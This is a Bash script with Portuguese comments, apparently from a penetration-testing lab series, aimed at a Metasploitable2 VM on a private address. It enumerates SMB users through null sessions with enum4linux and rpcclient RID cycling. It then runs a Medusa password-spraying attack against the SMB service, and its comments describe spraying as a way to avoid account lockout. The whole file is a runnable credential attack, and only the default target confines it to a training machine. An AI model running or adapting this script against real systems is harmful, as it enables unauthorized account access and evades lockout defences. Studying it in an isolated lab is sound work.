#!/bin/bash
# ==========================================================
# 04_smb_spray.sh
# Cenário 3: enumeração de usuários via SMB (RID cycling /
# rpcclient) seguida de password spraying com Medusa no
# módulo SMB do Metasploitable2 (Samba).
# ==========================================================

set -e

ALVO="${1:-192.168.56.101}"
USUARIOS="../wordlists/usuarios.txt"
USUARIOS_ENUMERADOS="usuarios_smb_enumerados.txt"
SENHAS="../wordlists/senhas.txt"

echo "[*] Alvo: $ALVO"
echo "[*] Etapa 1 - Enumeração de usuários via SMB (null session)"
echo ""

echo "[*] Tentando enumeração com enum4linux:"
enum4linux -U "$ALVO" | tee enum4linux_output.txt

echo ""
echo "[*] Tentando RID cycling com rpcclient (sessão nula):"
rpcclient -U "" -N "$ALVO" -c "enumdomusers" | tee rpcclient_output.txt

# Extrai só os nomes de usuário encontrados para uma wordlist própria
grep -oP '(?<=\[)[^\]]+(?=\] rid)' rpcclient_output.txt > "$USUARIOS_ENUMERADOS" 2>/dev/null || true
cat "$USUARIOS" >> "$USUARIOS_ENUMERADOS"
sort -u -o "$USUARIOS_ENUMERADOS" "$USUARIOS_ENUMERADOS"

echo ""
echo "[*] Usuários combinados (enumerados + wordlist) salvos em $USUARIOS_ENUMERADOS"
echo ""
echo "[*] Etapa 2 - Password spraying com Medusa (módulo SMB)"
echo "    Spraying = poucas senhas comuns contra MUITOS usuários,"
echo "    para evitar lockout de conta (diferente do brute force clássico)."
echo ""

medusa -h "$ALVO" \
       -U "$USUARIOS_ENUMERADOS" \
       -P "$SENHAS" \
       -M smbnt \
       -t 2 \
       -f \
       -v 6
